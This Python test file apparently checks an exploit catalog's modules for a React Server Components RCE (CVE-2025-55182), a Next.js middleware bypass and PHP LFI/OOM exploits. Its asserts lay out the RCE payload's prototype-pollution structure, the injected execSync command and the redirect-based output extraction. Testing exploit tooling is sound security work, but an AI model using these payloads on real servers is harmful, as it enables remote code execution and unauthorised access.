import importlib.util
import json
from pathlib import Path

REPO = Path(__file__).resolve().parents[1]
R = REPO / "catalog" / "recipes"


def _load(path: Path):
    name = "recipe_" + "_".join(path.parent.parts[-3:]).replace("-", "_").replace(".", "_")
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    spec.loader.exec_module(mod)
    return mod


# --------------------------------------------------------------------------- CVE-2025-55182
def test_rsc_rce_payload_shape():
    m = _load(R / "2025/CVE-2025-55182/rsc-rce/exploit.py")
    part0 = json.loads(m.build_part0("id"))
    assert part0["status"] == "resolved_model" and part0["reason"] == -1
    assert part0["then"] == "$1:__proto__:then"
    assert part0["value"] == '{"then":"$B1337"}'
    assert part0["_response"]["_formData"]["get"] == "$1:constructor:constructor"
    assert part0["_response"]["_chunks"] == "$Q2"
    assert "execSync('id')" in part0["_response"]["_prefix"]
    assert "/login?a=${res};307;" in part0["_response"]["_prefix"]
    body = m.build_body("cat /flag").decode("utf-8")
    assert 'name="0"' in body and 'name="1"' in body and 'name="2"' in body
    assert '"$@0"' in body and body.rstrip().endswith("--")


def test_rsc_rce_cmd_escaping_and_extract():
    m = _load(R / "2025/CVE-2025-55182/rsc-rce/exploit.py")
    part0 = json.loads(m.build_part0("echo 'x'"))
    assert "execSync('echo \\'x\\'')" in part0["_response"]["_prefix"]

    out = m.extract_output(500, {"x-action-redirect": "/login?a=uid=0(root) gid=0(root);307;"}, "")
    assert out == "uid=0(root) gid=0(root)"
    body = '0:E{"digest":"NEXT_REDIRECT;push;/login?a=hello-world;307;"}'
    assert m.extract_output(500, {}, body) == "hello-world"
    assert m.extract_output(200, {}, "ok") is None


def test_rsc_probe_judgement():
    m = _load(R / "2025/CVE-2025-55182/rsc-rce/probe.py")
    assert m.is_vulnerable(500, {}, '0:E{"digest":"x"}') is True
    assert m.is_vulnerable(500, {"server": "vercel"}, 'E{"digest":"x"}') is False
    assert m.is_vulnerable(500, {"netlify-vary": "x"}, 'E{"digest":"x"}') is False
    assert m.is_vulnerable(200, {}, 'E{"digest":"x"}') is False
    assert m.is_vulnerable(500, {}, "no marker") is False


# --------------------------------------------------------------------------- CVE-2025-29927
def test_29927_judge_and_candidates():
    m = _load(R / "2025/CVE-2025-29927/middleware-bypass/exploit.py")
    assert m.CANDIDATE_HEADERS[0] == "middleware"
    assert len(m.CANDIDATE_HEADERS) >= 3
    assert m.judge_bypass(307, "", 200, "<h1>Admin</h1><pre>flag{x}</pre>") is True
    assert m.judge_bypass(307, "", 307, "") is False
    assert m.judge_bypass(307, "", 200, "Request Rejected") is False
    assert m.judge_bypass(200, "<h1>Sign in</h1>", 200, "<h1>Sign in</h1>") is False
    assert m.judge_bypass(200, "login page", 200, "login page") is False
    assert m.judge_bypass(200, "Sign in page", 200, "Admin flag{x}") is True
    assert m.join_url("http://h:3000/", "/admin") == "http://h:3000/admin"


# --------------------------------------------------------------------------- CVE-2026-109618
def test_session_lfi_helpers():
    m = _load(R / "2026/CVE-2026-109618/session-lfi/exploit.py")
    assert m.plan_mode("auto", 1) is False and m.plan_mode("auto", 2) is True
    assert m.plan_mode("0", 3) is False
    assert m.plan_mode("1", 1) is True
    assert m.parse_target("http://127.0.0.1:8080") == ("127.0.0.1", 8080, False)
    assert m.parse_target("https://target.example")[1:] == (443, True)


def test_modphp_wrapper_argv():
    m = _load(R / "2026/CVE-2026-109618/modphp-oom/exploit.py")
    env = {"B2L_PROFILE": "bookworm", "B2L_FETCH_PATH": "/x", "B2L_ZIF_OFFSET": "0x43A870"}
    argv = m.build_argv("http://t/index.php", "id>/out/p1", env, "C:/out/p1")
    assert argv[1].endswith("upstream_exploit.py")
    assert argv[argv.index("-u") + 1] == "http://t/index.php"
    assert argv[argv.index("-c") + 1] == "id>/out/p1"
    assert argv[argv.index("--fetch") + 1] == "/x"
    assert argv[argv.index("--zif-offset") + 1] == "0x43A870"
    assert argv[argv.index("--proof-file") + 1] == "C:/out/p1"
    assert argv[argv.index("--profile") + 1] == "bookworm"
    # 默认值：空 env 走 bookworm + 默认 proof
    argv2 = m.build_argv("http://t/", "id", {}, "D:/p")
    assert argv2[argv2.index("--profile") + 1] == "bookworm"
    assert argv2[argv2.index("--proof-file") + 1] == "D:/p"
    assert "--fetch" not in argv2


def test_updated_records(catalog):
    rec = catalog.get("CVE-2026-109618")
    assert {r.dir_name for r in rec.recipes} == {"session-lfi", "modphp-oom"}
    assert "8.4.27" in rec.affects[0].fixed
    rec2 = catalog.get("CVE-2026-109619")
    assert rec2 is not None and rec2.recipes == []
    assert catalog.get("php2shell").id == "CVE-2026-109618"
